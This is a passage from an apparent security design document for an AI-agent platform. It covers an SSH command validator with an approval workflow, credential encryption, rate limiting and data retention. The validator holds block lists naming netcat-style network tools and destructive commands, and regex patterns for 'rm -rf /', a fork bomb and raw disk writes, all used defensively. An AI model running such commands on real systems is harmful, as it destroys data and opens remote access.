GRANT CONNECT ON DATABASE user_database TO happen_readonly;
GRANT USAGE ON SCHEMA public TO happen_readonly;
GRANT SELECT ON ALL TABLES IN SCHEMA public TO happen_readonly;
ALTER DEFAULT PRIVILEGES IN SCHEMA public GRANT SELECT ON TABLES TO happen_readonly;

# Revoke dangerous privileges
REVOKE CREATE ON SCHEMA public FROM happen_readonly;
REVOKE ALL ON DATABASE postgres FROM happen_readonly;

# MySQL
CREATE USER 'happen_readonly'@'%' IDENTIFIED BY 'secure_password';
GRANT SELECT ON user_database.* TO 'happen_readonly'@'%';
FLUSH PRIVILEGES;
```

---

## 4. SSH Execution Security (Phase 3)

### 4.1 Command Allowlist Approach

```python
# app/integrations/ssh/ssh_executor.py

from typing import List, Dict, Optional
import paramiko
import re
from enum import Enum

class CommandRiskLevel(str, Enum):
    SAFE = "safe"           # Auto-approve
    MODERATE = "moderate"   # Require confirmation
    DANGEROUS = "dangerous" # Block or require admin approval

class SSHCommandValidator:
    """
    Validate SSH commands with allowlist + risk assessment.
    """
    
    # Allowlisted safe commands (auto-approve)
    SAFE_COMMANDS = {
        'ls', 'pwd', 'whoami', 'date', 'echo', 'cat',
        'head', 'tail', 'wc', 'grep', 'find', 'df', 'du',
        'ps', 'top', 'uptime', 'free', 'hostname',
    }
    
    # Moderate risk (require user confirmation)
    MODERATE_COMMANDS = {
        'mkdir', 'touch', 'cp', 'mv', 'chmod',
        'git', 'npm', 'pip', 'python', 'node',
        'docker ps', 'docker logs',
    }
    
    # Blocked commands (never allow)
    BLOCKED_COMMANDS = {
        'rm', 'rmdir', 'dd', 'mkfs',  # Destructive
        'sudo', 'su', 'passwd',        # Privilege escalation
        'shutdown', 'reboot', 'halt',  # System control
        'iptables', 'ufw', 'firewall', # Network config
        'crontab', 'systemctl',        # System services
        'nc', 'netcat', 'ncat',        # Network tools
        'curl -X POST', 'wget -O',     # Potentially dangerous downloads
    }
    
    def classify_command(self, command: str) -> CommandRiskLevel:
        """Classify command risk level."""
        # Normalize command
        cmd = command.strip().lower()
        base_cmd = cmd.split()[0] if cmd.split() else ''
        
        # Check blocklist
        for blocked in self.BLOCKED_COMMANDS:
            if blocked in cmd:
                return CommandRiskLevel.DANGEROUS
        
        # Check safelist
        if base_cmd in self.SAFE_COMMANDS:
            # Additional checks for safe commands
            if '>' in cmd or '>>' in cmd or '|' in cmd or ';' in cmd:
                return CommandRiskLevel.MODERATE  # Redirection/piping
            return CommandRiskLevel.SAFE
        
        # Check moderate list
        if base_cmd in self.MODERATE_COMMANDS:
            return CommandRiskLevel.MODERATE
        
        # Unknown command - moderate by default
        return CommandRiskLevel.MODERATE
    
    def validate_command(self, command: str, risk_level: CommandRiskLevel) -> None:
        """
        Validate command before execution.
        
        Raises:
            ValueError: If command is dangerous or malformed
        """
        # 1. Check length
        if len(command) > 1000:
            raise ValueError("Command too long (max 1000 characters)")
        
        # 2. Block dangerous patterns
        dangerous_patterns = [
            r'rm\s+-rf\s+/',        # Delete root
            r':\(\)\{.*\}',         # Fork bomb
            r'>\s*/dev/sd[a-z]',    # Direct disk write
            r'\$\(.*\)',            # Command substitution (potential injection)
            r'`.*`',                # Backtick command substitution
        ]
        
        for pattern in dangerous_patterns:
            if re.search(pattern, command, re.IGNORECASE):
                raise ValueError("Command contains dangerous pattern")
        
        # 3. Check for command chaining abuse
        chain_count = command.count(';') + command.count('&&') + command.count('||')
        if chain_count > 3:
            raise ValueError("Too many chained commands (max 3)")
        
        # 4. Block if classified as dangerous
        if risk_level == CommandRiskLevel.DANGEROUS:
            raise ValueError("Command blocked for security reasons")

class SSHExecutor:
    """
    Execute SSH commands with security controls.
    """
    
    EXECUTION_TIMEOUT = 60  # seconds
    MAX_OUTPUT_SIZE = 1024 * 1024  # 1 MB
    
    def __init__(self, config: Dict):
        self.config = config
        self.validator = SSHCommandValidator()
    
    async def execute_command(
        self,
        command: str,
        user_id: UUID,
        approved: bool = False
    ) -> Dict[str, Any]:
        """
        Execute SSH command with security controls.
        
        Args:
            command: Command to execute
            user_id: User requesting execution
            approved: Whether user explicitly approved execution
        
        Returns:
            Execution result with stdout, stderr, exit_code
        """
        # 1. Classify command
        risk_level = self.validator.classify_command(command)
        
        # 2. Validate command
        try:
            self.validator.validate_command(command, risk_level)
        except ValueError as e:
            return {
                "success": False,
                "error": str(e),
                "risk_level": risk_level.value
            }
        
        # 3. Check if approval required
        if risk_level == CommandRiskLevel.MODERATE and not approved:
            return {
                "success": False,
                "approval_required": True,
                "risk_level": risk_level.value,
                "message": "This command requires your approval before execution"
            }
        
        # 4. Create audit log entry
        audit_log = await self._create_audit_log(user_id, command, risk_level)
        
        # 5. Execute in sandbox (if configured)
        if self.config.get('use_sandbox'):
            result = await self._execute_in_sandbox(command)
        else:
            result = await self._execute_direct(command)
        
        # 6. Update audit log with result
        await self._update_audit_log(audit_log, result)
        
        return result
    
    async def _execute_direct(self, command: str) -> Dict[str, Any]:
        """Execute command via SSH."""
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        
        try:
            # Connect
            ssh.connect(
                hostname=self.config['host'],
                port=self.config.get('port', 22),
                username=self.config['username'],
                password=self.config.get('password'),
                key_filename=self.config.get('key_file'),
                timeout=10
            )
            
            # Execute with timeout
            stdin, stdout, stderr = ssh.exec_command(
                command,
                timeout=self.EXECUTION_TIMEOUT
            )
            
            # Read output (limited)
            stdout_data = stdout.read(self.MAX_OUTPUT_SIZE).decode('utf-8', errors='replace')
            stderr_data = stderr.read(self.MAX_OUTPUT_SIZE).decode('utf-8', errors='replace')
            exit_code = stdout.channel.recv_exit_status()
            
            # Check if output was truncated
            truncated = len(stdout_data) >= self.MAX_OUTPUT_SIZE
            
            return {
                "success": True,
                "stdout": stdout_data,
                "stderr": stderr_data,
                "exit_code": exit_code,
                "truncated": truncated
            }
            
        except paramiko.AuthenticationException:
            return {"success": False, "error": "Authentication failed"}
        except paramiko.SSHException as e:
            return {"success": False, "error": f"SSH error: {str(e)}"}
        except socket.timeout:
            return {"success": False, "error": "Command timed out"}
        finally:
            ssh.close()
    
    async def _execute_in_sandbox(self, command: str) -> Dict[str, Any]:
        """
        Execute command in Docker sandbox (recommended for production).
        """
        # Use Docker SDK to execute in isolated container
        import docker
        
        client = docker.from_env()
        
        try:
            # Create sandbox container
            container = client.containers.run(
                image="alpine:latest",  # Minimal image
                command=["sh", "-c", command],
                detach=True,
                mem_limit="256m",       # Memory limit
                cpu_period=100000,
                cpu_quota=50000,        # 50% CPU
                network_mode="none",    # No network access
                remove=True,
                stdout=True,
                stderr=True
            )
            
            # Wait for completion with timeout
            exit_code = container.wait(timeout=self.EXECUTION_TIMEOUT)
            
            # Get logs
            logs = container.logs()
            
            return {
                "success": True,
                "stdout": logs.decode('utf-8', errors='replace'),
                "stderr": "",
                "exit_code": exit_code,
                "sandbox": True
            }
            
        except docker.errors.ContainerError as e:
            return {"success": False, "error": f"Container error: {str(e)}"}
        except Exception as e:
            return {"success": False, "error": f"Execution failed: {str(e)}"}
    
    async def _create_audit_log(
        self,
        user_id: UUID,
        command: str,
        risk_level: CommandRiskLevel
    ) -> UUID:
        """Create audit log entry for SSH execution."""
        log_entry = SSHAuditLog(
            user_id=user_id,
            command=command,
            risk_level=risk_level,
            executed_at=datetime.utcnow()
        )
        # Save to database
        return log_entry.id
    
    async def _update_audit_log(self, log_id: UUID, result: Dict) -> None:
        """Update audit log with execution result."""
        # Update database record
        pass
```

### 4.2 Approval Workflow

```python
# app/models/ssh_execution.py

class SSHExecutionRequest(Base):
    """Pending SSH execution requests requiring approval."""
    __tablename__ = "ssh_execution_requests"
    
    id = Column(UUID(as_uuid=True), primary_key=True, default=uuid.uuid4)
    user_id = Column(UUID(as_uuid=True), ForeignKey("users.id"))
    integration_id = Column(UUID(as_uuid=True), ForeignKey("integrations.id"))
    command = Column(Text, nullable=False)
    risk_level = Column(String, nullable=False)
    status = Column(String, default="pending")  # pending, approved, rejected, executed
    requested_at = Column(DateTime, default=datetime.utcnow)
    approved_at = Column(DateTime, nullable=True)
    executed_at = Column(DateTime, nullable=True)
    expires_at = Column(DateTime)  # Auto-expire after 5 minutes
    result = Column(JSON, nullable=True)
    
    user = relationship("User")

class SSHAuditLog(Base):
    """Audit log for all SSH executions."""
    __tablename__ = "ssh_audit_logs"
    
    id = Column(UUID(as_uuid=True), primary_key=True, default=uuid.uuid4)
    user_id = Column(UUID(as_uuid=True), ForeignKey("users.id"))
    integration_id = Column(UUID(as_uuid=True), ForeignKey("integrations.id"))
    command = Column(Text, nullable=False)
    risk_level = Column(String, nullable=False)
    approved = Column(Boolean, default=False)
    executed_at = Column(DateTime, default=datetime.utcnow)
    exit_code = Column(Integer, nullable=True)
    output_size = Column(Integer, nullable=True)
    error = Column(Text, nullable=True)
    ip_address = Column(String, nullable=True)
    
    user = relationship("User")

# app/api/v1/ssh.py

@router.post("/ssh/execute")
async def execute_ssh_command(
    integration_id: UUID,
    command: str,
    approved: bool = False,
    user: User = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Execute SSH command with approval workflow.
    """
    # Verify permission
    if not has_permission(user, Permission.USE_SSH_INTEGRATION):
        raise HTTPException(status_code=403, detail="SSH access requires Pro plan")
    
    # Get integration
    integration = verify_integration_ownership(integration_id, user.id, db)
    
    # Decrypt config
    config = json.loads(decrypt(integration.config))
    
    # Execute
    executor = SSHExecutor(config)
    result = await executor.execute_command(command, user.id, approved)
    
    # If approval required, create request
    if result.get("approval_required"):
        request = SSHExecutionRequest(
            user_id=user.id,
            integration_id=integration_id,
            command=command,
            risk_level=result["risk_level"],
            expires_at=datetime.utcnow() + timedelta(minutes=5)
        )
        db.add(request)
        db.commit()
        
        return {
            "approval_required": True,
            "request_id": request.id,
            "message": result["message"],
            "expires_in_seconds": 300
        }
    
    return result

@router.post("/ssh/approve/{request_id}")
async def approve_ssh_command(
    request_id: UUID,
    user: User = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Approve and execute pending SSH command."""
    # Get request
    request = db.query(SSHExecutionRequest).filter(
        SSHExecutionRequest.id == request_id,
        SSHExecutionRequest.user_id == user.id,
        SSHExecutionRequest.status == "pending"
    ).first()
    
    if not request:
        raise HTTPException(status_code=404, detail="Request not found")
    
    # Check expiration
    if datetime.utcnow() > request.expires_at:
        request.status = "expired"
        db.commit()
        raise HTTPException(status_code=400, detail="Request expired")
    
    # Mark as approved
    request.status = "approved"
    request.approved_at = datetime.utcnow()
    db.commit()
    
    # Execute command
    integration = db.query(Integration).filter(Integration.id == request.integration_id).first()
    config = json.loads(decrypt(integration.config))
    
    executor = SSHExecutor(config)
    result = await executor.execute_command(request.command, user.id, approved=True)
    
    # Update request with result
    request.status = "executed"
    request.executed_at = datetime.utcnow()
    request.result = result
    db.commit()
    
    return result
```

---

## 5. Credential Storage

### 5.1 Encryption at Rest

```python
# app/core/encryption.py

from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2
from cryptography.hazmat.backends import default_backend
import base64
import os
from typing import Union

class CredentialEncryption:
    """
    Secure credential encryption using Fernet (AES-128).
    """
    
    def __init__(self, encryption_key: str):
        """
        Initialize with encryption key.
        
        Key should be generated with: Fernet.generate_key()
        Store in environment variable, never in code!
        """
        self.cipher = Fernet(encryption_key.encode())
    
    def encrypt(self, data: Union[str, dict]) -> str:
        """
        Encrypt credential data.
        
        Args:
            data: String or dict to encrypt
        
        Returns:
            Base64 encoded encrypted string
        """
        # Convert dict to JSON string
        if isinstance(data, dict):
            import json
            data = json.dumps(data)
        
        # Encrypt
        encrypted = self.cipher.encrypt(data.encode())
        
        # Return as string
        return encrypted.decode()
    
    def decrypt(self, encrypted_data: str) -> str:
        """
        Decrypt credential data.
        
        Args:
            encrypted_data: Base64 encoded encrypted string
        
        Returns:
            Decrypted string
        """
        try:
            decrypted = self.cipher.decrypt(encrypted_data.encode())
            return decrypted.decode()
        except Exception as e:
            logger.error(f"Decryption failed: {e}")
            raise ValueError("Failed to decrypt credentials")
    
    def decrypt_to_dict(self, encrypted_data: str) -> dict:
        """Decrypt and parse as JSON dict."""
        import json
        decrypted = self.decrypt(encrypted_data)
        return json.loads(decrypted)

# Singleton instance
_credential_encryption = None

def get_credential_encryption() -> CredentialEncryption:
    """Get credential encryption instance."""
    global _credential_encryption
    
    if _credential_encryption is None:
        encryption_key = settings.ENCRYPTION_KEY
        
        if not encryption_key:
            raise ValueError("ENCRYPTION_KEY not configured")
        
        _credential_encryption = CredentialEncryption(encryption_key)
    
    return _credential_encryption

# Convenience functions
def encrypt_credentials(data: Union[str, dict]) -> str:
    """Encrypt credentials."""
    return get_credential_encryption().encrypt(data)

def decrypt_credentials(encrypted_data: str) -> str:
    """Decrypt credentials."""
    return get_credential_encryption().decrypt(encrypted_data)

def decrypt_credentials_to_dict(encrypted_data: str) -> dict:
    """Decrypt credentials to dict."""
    return get_credential_encryption().decrypt_to_dict(encrypted_data)
```

### 5.2 AWS Secrets Manager Integration (Production)

```python
# app/core/secrets_manager.py

import boto3
import json
from typing import Dict, Any
from functools import lru_cache

class SecretsManager:
    """
    Manage secrets using AWS Secrets Manager.
    
    Use for production instead of environment variables.
    """
    
    def __init__(self, region_name: str = "us-east-1"):
        self.client = boto3.client("secretsmanager", region_name=region_name)
        self._cache = {}
    
    @lru_cache(maxsize=128)
    def get_secret(self, secret_name: str) -> Dict[str, Any]:
        """
        Retrieve secret from AWS Secrets Manager.
        
        Cached to avoid repeated API calls.
        """
        try:
            response = self.client.get_secret_value(SecretId=secret_name)
            
            if 'SecretString' in response:
                return json.loads(response['SecretString'])
            else:
                # Binary secret
                import base64
                return json.loads(base64.b64decode(response['SecretBinary']))
        
        except Exception as e:
            logger.error(f"Failed to retrieve secret {secret_name}: {e}")
            raise
    
    def store_secret(self, secret_name: str, secret_value: Dict[str, Any]) -> None:
        """Store or update secret."""
        try:
            self.client.put_secret_value(
                SecretId=secret_name,
                SecretString=json.dumps(secret_value)
            )
        except self.client.exceptions.ResourceNotFoundException:
            # Create if doesn't exist
            self.client.create_secret(
                Name=secret_name,
                SecretString=json.dumps(secret_value)
            )
    
    def delete_secret(self, secret_name: str) -> None:
        """Delete secret (with recovery window)."""
        self.client.delete_secret(
            SecretId=secret_name,
            RecoveryWindowInDays=7  # 7-day recovery window
        )
    
    def rotate_secret(self, secret_name: str) -> None:
        """Trigger secret rotation."""
        self.client.rotate_secret(SecretId=secret_name)

# Usage in integration storage
class IntegrationService:
    
    def __init__(self, db: Session):
        self.db = db
        self.secrets_manager = SecretsManager() if settings.USE_SECRETS_MANAGER else None
    
    def store_integration_credentials(
        self,
        integration_id: UUID,
        credentials: Dict[str, Any]
    ) -> None:
        """Store integration credentials securely."""
        
        if settings.USE_SECRETS_MANAGER:
            # Store in AWS Secrets Manager
            secret_name = f"agentforge/integration/{integration_id}"
            self.secrets_manager.store_secret(secret_name, credentials)
            
            # Store reference in database
            encrypted_config = encrypt_credentials({"secret_name": secret_name})
        else:
            # Fallback: Encrypt and store in database
            encrypted_config = encrypt_credentials(credentials)
        
        integration = self.db.query(Integration).filter(Integration.id == integration_id).first()
        integration.config = encrypted_config
        self.db.commit()
    
    def retrieve_integration_credentials(self, integration_id: UUID) -> Dict[str, Any]:
        """Retrieve integration credentials."""
        integration = self.db.query(Integration).filter(Integration.id == integration_id).first()
        
        if settings.USE_SECRETS_MANAGER:
            # Retrieve from AWS Secrets Manager
            config = decrypt_credentials_to_dict(integration.config)
            secret_name = config.get("secret_name")
            return self.secrets_manager.get_secret(secret_name)
        else:
            # Decrypt from database
            return decrypt_credentials_to_dict(integration.config)
```

### 5.3 Key Rotation Policy

```python
# app/workers/key_rotation.py

from app.workers.celery_app import celery_app
from datetime import datetime, timedelta

@celery_app.task
def rotate_encryption_keys():
    """
    Periodic task to rotate encryption keys.
    
    Run monthly or after security incident.
    """
    logger.info("Starting encryption key rotation")
    
    # 1. Generate new encryption key
    new_key = Fernet.generate_key().decode()
    
    # 2. Retrieve old key
    old_key = settings.ENCRYPTION_KEY
    
    # 3. Re-encrypt all credentials
    db = SessionLocal()
    try:
        integrations = db.query(Integration).all()
        
        old_cipher = Fernet(old_key.encode())
        new_cipher = Fernet(new_key.encode())
        
        for integration in integrations:
            # Decrypt with old key
            decrypted = old_cipher.decrypt(integration.config.encode()).decode()
            
            # Encrypt with new key
            integration.config = new_cipher.encrypt(decrypted.encode()).decode()
        
        db.commit()
        
        logger.info(f"Rotated keys for {len(integrations)} integrations")
        
        # 4. Update key in Secrets Manager
        secrets_manager = SecretsManager()
        secrets_manager.store_secret("agentforge/encryption-key", {"key": new_key})
        
        # 5. Notify ops team to update environment variable
        logger.warning("MANUAL ACTION REQUIRED: Update ENCRYPTION_KEY environment variable")
        
    except Exception as e:
        logger.error(f"Key rotation failed: {e}")
        db.rollback()
        raise
    finally:
        db.close()

# Schedule: Run monthly
celery_app.conf.beat_schedule["rotate-encryption-keys"] = {
    "task": "app.workers.key_rotation.rotate_encryption_keys",
    "schedule": crontab(day_of_month=1, hour=3, minute=0)  # 1st of month, 3 AM
}
```

### 5.4 Never Log Credentials

```python
# app/core/logging.py

import logging
import re
from typing import Any

class SensitiveDataFilter(logging.Filter):
    """
    Filter sensitive data from logs.
    """
    
    # Patterns to redact
    SENSITIVE_PATTERNS = [
        (r'password["\']?\s*[:=]\s*["\']?([^"\'&\s]+)', 'password=***REDACTED***'),
        (r'api_key["\']?\s*[:=]\s*["\']?([^"\'&\s]+)', 'api_key=***REDACTED***'),
        (r'token["\']?\s*[:=]\s*["\']?([^"\'&\s]+)', 'token=***REDACTED***'),
        (r'secret["\']?\s*[:=]\s*["\']?([^"\'&\s]+)', 'secret=***REDACTED***'),
        (r'Authorization:\s*Bearer\s+([^\s]+)', 'Authorization: Bearer ***REDACTED***'),
        (r'clerk_secret_key["\']?\s*[:=]\s*["\']?([^"\'&\s]+)', 'clerk_secret_key=***REDACTED***'),
    ]
    
    def filter(self, record: logging.LogRecord) -> bool:
        """Filter log record and redact sensitive data."""
        if record.msg:
            message = str(record.msg)
            
            for pattern, replacement in self.SENSITIVE_PATTERNS:
                message = re.sub(pattern, replacement, message, flags=re.IGNORECASE)
            
            record.msg = message
        
        return True

# Configure logging with filter
def setup_logging():
    """Setup logging with sensitive data filtering."""
    handler = logging.StreamHandler()
    handler.addFilter(SensitiveDataFilter())
    
    logging.basicConfig(
        level=logging.INFO,
        format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
        handlers=[handler]
    )
    
    logger = logging.getLogger("agentforge")
    logger.addFilter(SensitiveDataFilter())
    
    return logger

logger = setup_logging()

# Usage
logger.info("User config: {'password': 'secret123'}")  # Logs: {'password': '***REDACTED***'}
```

---

## 6. API Security

### 6.1 Rate Limiting

```python
# app/core/rate_limiting.py

from fastapi import HTTPException, status, Request
from typing import Callable
import redis
from datetime import datetime, timedelta
import asyncio

class RateLimiter:
    """
    Redis-based rate limiter with per-user and per-endpoint limits.
    """
    
    def __init__(self, redis_client: redis.Redis):
        self.redis = redis_client
    
    async def check_rate_limit(
        self,
        key: str,
        max_requests: int,
        window_seconds: int
    ) -> None:
        """
        Check if rate limit exceeded.
        
        Args:
            key: Unique identifier (e.g., user_id:endpoint)
            max_requests: Maximum requests allowed
            window_seconds: Time window in seconds
        
        Raises:
            HTTPException: If rate limit exceeded
        """
        # Sliding window counter using sorted sets
        now = datetime.utcnow().timestamp()
        window_start = now - window_seconds
        
        # Remove old entries
        self.redis.zremrangebyscore(key, 0, window_start)
        
        # Count requests in window
        current_requests = self.redis.zcard(key)
        
        if current_requests >= max_requests:
            # Get time until reset
            oldest = self.redis.zrange(key, 0, 0, withscores=True)
            if oldest:
                reset_at = oldest[0][1] + window_seconds
                retry_after = int(reset_at - now)
                
                raise HTTPException(
                    status_code=status.HTTP_429_TOO_MANY_REQUESTS,
                    detail=f"Rate limit exceeded. Retry after {retry_after} seconds.",
                    headers={"Retry-After": str(retry_after)}
                )
        
        # Add current request
        self.redis.zadd(key, {str(now): now})
        
        # Set expiration on key
        self.redis.expire(key, window_seconds)

# Rate limit configurations per plan
RATE_LIMITS = {
    "free": {
        "requests_per_minute": 10,
        "requests_per_hour": 100,
        "messages_per_day": 20,
        "file_uploads_per_day": 5,
    },
    "starter": {
        "requests_per_minute": 60,
        "requests_per_hour": 1000,
        "messages_per_day": 200,
        "file_uploads_per_day": 50,
    },
    "pro": {
        "requests_per_minute": 120,
        "requests_per_hour": 10000,
        "messages_per_day": float('inf'),
        "file_uploads_per_day": 1000,
    },
    "team": {
        "requests_per_minute": 200,
        "requests_per_hour": 20000,
        "messages_per_day": float('inf'),
        "file_uploads_per_day": float('inf'),
    }
}

# Dependency for rate limiting
def rate_limit(
    requests_per_minute: int = None,
    requests_per_hour: int = None,
    operation: str = "general"
):
    """
    Dependency to enforce rate limits.
    
    Usage:
        @router.get("/", dependencies=[Depends(rate_limit(requests_per_minute=10))])
    """
    async def rate_limit_dependency(
        request: Request,
        user: User = Depends(get_current_user)
    ):
        redis_client = request.app.state.redis
        rate_limiter = RateLimiter(redis_client)
        
        # Get user's plan limits
        plan_limits = RATE_LIMITS.get(user.plan.value, RATE_LIMITS["free"])
        
        # Check per-minute limit
        if requests_per_minute:
            rpm = requests_per_minute or plan_limits["requests_per_minute"]
            key = f"rate_limit:{user.id}:{operation}:minute"
            await rate_limiter.check_rate_limit(key, rpm, 60)
        
        # Check per-hour limit
        if requests_per_hour:
            rph = requests_per_hour or plan_limits["requests_per_hour"]
            key = f"rate_limit:{user.id}:{operation}:hour"
            await rate_limiter.check_rate_limit(key, rph, 3600)
        
        return user
    
    return rate_limit_dependency

# Specialized rate limit for chat messages
async def check_message_limit(user: User, db: Session):
    """Check daily message limit based on plan."""
    plan_limits = RATE_LIMITS.get(user.plan.value, RATE_LIMITS["free"])
    limit = plan_limits["messages_per_day"]
    
    if limit == float('inf'):
        return  # Unlimited
    
    # Check today's usage
    today = datetime.utcnow().date()
    usage = db.query(Usage).filter(
        Usage.user_id == user.id,
        Usage.date == today
    ).first()
    
    current_count = usage.messages_sent if usage else 0
    
    if current_count >= limit:
        raise HTTPException(
            status_code=status.HTTP_429_TOO_MANY_REQUESTS,
            detail=f"Daily message limit reached ({limit} messages). Upgrade your plan for more."
        )

# Apply to chat endpoint
@router.post(
    "/chat/sessions/{session_id}/messages",
    dependencies=[Depends(rate_limit(operation="chat"))]
)
async def send_message(
    session_id: UUID,
    message: ChatMessageCreate,
    user: User = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    # Check message limit
    await check_message_limit(user, db)
    
    # ... process message
```

### 6.2 CORS Configuration

```python
# app/main.py

from fastapi.middleware.cors import CORSMiddleware

app = FastAPI()

# CORS configuration
ALLOWED_ORIGINS = [
    "https://agentforge.com",
    "https://www.agentforge.com",
    "https://app.agentforge.com",
]

# Add staging/dev origins only in non-production
if settings.DEBUG:
    ALLOWED_ORIGINS.extend([
        "http://localhost:3000",
        "http://localhost:3001",
        "http://127.0.0.1:3000",
    ])

app.add_middleware(
    CORSMiddleware,
    allow_origins=ALLOWED_ORIGINS,
    allow_credentials=True,
    allow_methods=["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"],
    allow_headers=["*"],
    expose_headers=["X-Total-Count", "X-Page", "X-Per-Page"],
    max_age=3600,  # Cache preflight requests for 1 hour
)
```

### 6.3 HTTPS Enforcement

```python
# app/middleware/https.py

from fastapi import Request, HTTPException
from starlette.middleware.base import BaseHTTPMiddleware

class HTTPSRedirectMiddleware(BaseHTTPMiddleware):
    """Enforce HTTPS in production."""
    
    async def dispatch(self, request: Request, call_next):
        # Skip in development
        if settings.DEBUG:
            return await call_next(request)
        
        # Check if request is HTTPS
        if request.url.scheme != "https":
            # Check X-Forwarded-Proto header (for load balancers)
            forwarded_proto = request.headers.get("X-Forwarded-Proto")
            
            if forwarded_proto != "https":
                # Redirect to HTTPS
                url = request.url.replace(scheme="https")
                return RedirectResponse(url=str(url), status_code=301)
        
        return await call_next(request)

# Add to app
app.add_middleware(HTTPSRedirectMiddleware)

# Strict Transport Security header
@app.middleware("http")
async def add_hsts_header(request: Request, call_next):
    response = await call_next(request)
    
    if not settings.DEBUG:
        # HSTS: Force HTTPS for 1 year
        response.headers["Strict-Transport-Security"] = "max-age=31536000; includeSubDomains"
    
    return response
```

### 6.4 Request Size Limits

```python
# app/middleware/request_limits.py

from fastapi import Request, HTTPException, status
from starlette.middleware.base import BaseHTTPMiddleware

class RequestSizeLimitMiddleware(BaseHTTPMiddleware):
    """Limit request body size to prevent DoS."""
    
    MAX_REQUEST_SIZE = 100 * 1024 * 1024  # 100 MB (for file uploads)
    MAX_JSON_SIZE = 10 * 1024 * 1024      # 10 MB for JSON
    
    async def dispatch(self, request: Request, call_next):
        # Check Content-Length header
        content_length = request.headers.get("content-length")
        
        if content_length:
            content_length = int(content_length)
            
            # Different limits for different content types
            if request.headers.get("content-type", "").startswith("application/json"):
                max_size = self.MAX_JSON_SIZE
            else:
                max_size = self.MAX_REQUEST_SIZE
            
            if content_length > max_size:
                raise HTTPException(
                    status_code=status.HTTP_413_REQUEST_ENTITY_TOO_LARGE,
                    detail=f"Request too large (max {max_size // (1024**2)} MB)"
                )
        
        return await call_next(request)

app.add_middleware(RequestSizeLimitMiddleware)
```

### 6.5 API Versioning

```python
# app/main.py

from fastapi import APIRouter

# API v1 router
api_v1 = APIRouter(prefix="/api/v1")

# Include all v1 endpoints
api_v1.include_router(auth.router, prefix="/auth", tags=["auth"])
api_v1.include_router(workspaces.router, prefix="/workspaces", tags=["workspaces"])
api_v1.include_router(agents.router, prefix="/agents", tags=["agents"])
# ... etc

# Mount versioned API
app.include_router(api_v1)

# Deprecation headers
@api_v1.middleware("http")
async def add_api_version_headers(request: Request, call_next):
    response = await call_next(request)
    response.headers["X-API-Version"] = "1.0"
    return response
```

---

## 7. Data Privacy

### 7.1 Per-User Data Isolation

**Database Level (Row-Level Security):**

```sql
-- Enable RLS on sensitive tables
ALTER TABLE files ENABLE ROW LEVEL SECURITY;
ALTER TABLE agents ENABLE ROW LEVEL SECURITY;
ALTER TABLE integrations ENABLE ROW LEVEL SECURITY;

-- Policy: Users can only access their own files
CREATE POLICY user_files_policy ON files
    FOR ALL
    USING (
        folder_id IN (
            SELECT f.id FROM folders f
            JOIN workspaces w ON f.workspace_id = w.id
            WHERE w.user_id = current_setting('app.current_user_id')::uuid
        )
    );

-- Policy: Users can only access their own agents
CREATE POLICY user_agents_policy ON agents
    FOR ALL
    USING (
        workspace_id IN (
            SELECT id FROM workspaces
            WHERE user_id = current_setting('app.current_user_id')::uuid
        )
    );

-- Set current user in session
-- Call this at the start of each database session
SELECT set_config('app.current_user_id', '${user_id}', false);
```

**Application Level:**

```python
# Always filter by user_id in queries
# ✅ GOOD
files = db.query(File).join(Folder).join(Workspace).filter(
    Workspace.user_id == current_user.id
).all()

# ❌ BAD
files = db.query(File).all()  # Returns all users' files!
```

**Vector Store (Qdrant):**

```python
# Always filter by user_id in vector searches
results = qdrant.search(
    collection_name="agentforge_vectors",
    query_vector=embedding,
    query_filter=Filter(
        must=[
            FieldCondition(key="user_id", match={"value": str(user_id)})
        ]
    ),
    limit=5
)
```

**S3 Bucket Policies:**

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": {
        "AWS": "arn:aws:iam::ACCOUNT:role/agentforge-backend"
      },
      "Action": [
        "s3:GetObject",
        "s3:PutObject",
        "s3:DeleteObject"
      ],
      "Resource": "arn:aws:s3:::agentforge-files/*",
      "Condition": {
        "StringLike": {
          "s3:prefix": "users/${aws:userid}/*"
        }
      }
    }
  ]
}
```

### 7.2 Data Retention Policy

```python
# app/models/data_retention.py

class DataRetentionPolicy:
    """
    Data retention periods by data type.
    """
    
    # Retention periods (in days)
    CHAT_MESSAGES = 90          # Delete after 90 days
    AUDIT_LOGS = 365            # Keep for 1 year
    DELETED_FILES = 30          # Soft delete, purge after 30 days
    INACTIVE_ACCOUNTS = 730     # Delete after 2 years of inactivity
    SSH_LOGS = 90               # SSH execution logs
    
    @staticmethod
    def apply_retention(db: Session):
        """Apply retention policy to all data types."""
        from datetime import datetime, timedelta
        
        now = datetime.utcnow()
        
        # 1. Delete old chat messages
        chat_cutoff = now - timedelta(days=DataRetentionPolicy.CHAT_MESSAGES)
        old_messages = db.query(ChatMessage).filter(
            ChatMessage.created_at < chat_cutoff
        ).delete()
        logger.info(f"Deleted {old_messages} old chat messages")
        
        # 2. Delete old audit logs
        audit_cutoff = now - timedelta(days=DataRetentionPolicy.AUDIT_LOGS)
        old_audits = db.query(SSHAuditLog).filter(
            SSHAuditLog.executed_at < audit_cutoff
        ).delete()
        logger.info(f"Deleted {old_audits} old audit logs")
        
        # 3. Purge soft-deleted files
        file_cutoff = now - timedelta(days=DataRetentionPolicy.DELETED_FILES)
        deleted_files = db.query(File).filter(
            File.deleted_at < file_cutoff,
            File.deleted_at.isnot(None)
        ).all()
        
        s3_client = S3Client()
        for file in deleted_files:
            # Delete from S3
            s3_client.delete(file.s3_key)
            
            # Delete from Qdrant
            rag_service = RAGService()
            rag_service.delete_file_vectors(file.id)
            
            # Delete from DB
            db.delete(file)
        
        logger.info(f"Purged {len(deleted_files)} soft-deleted files")
        
        # 4. Delete inactive accounts
        inactive_cutoff = now - timedelta(days=DataRetentionPolicy.INACTIVE_ACCOUNTS)
        inactive_users = db.query(User).filter(
            User.last_login_at < inactive_cutoff
        ).all()
        
        for user in inactive_users:
            # Send notification before deletion
            # ... (implementation)
            pass
        
        db.commit()

# Scheduled task
@celery_app.task
def apply_data_retention():
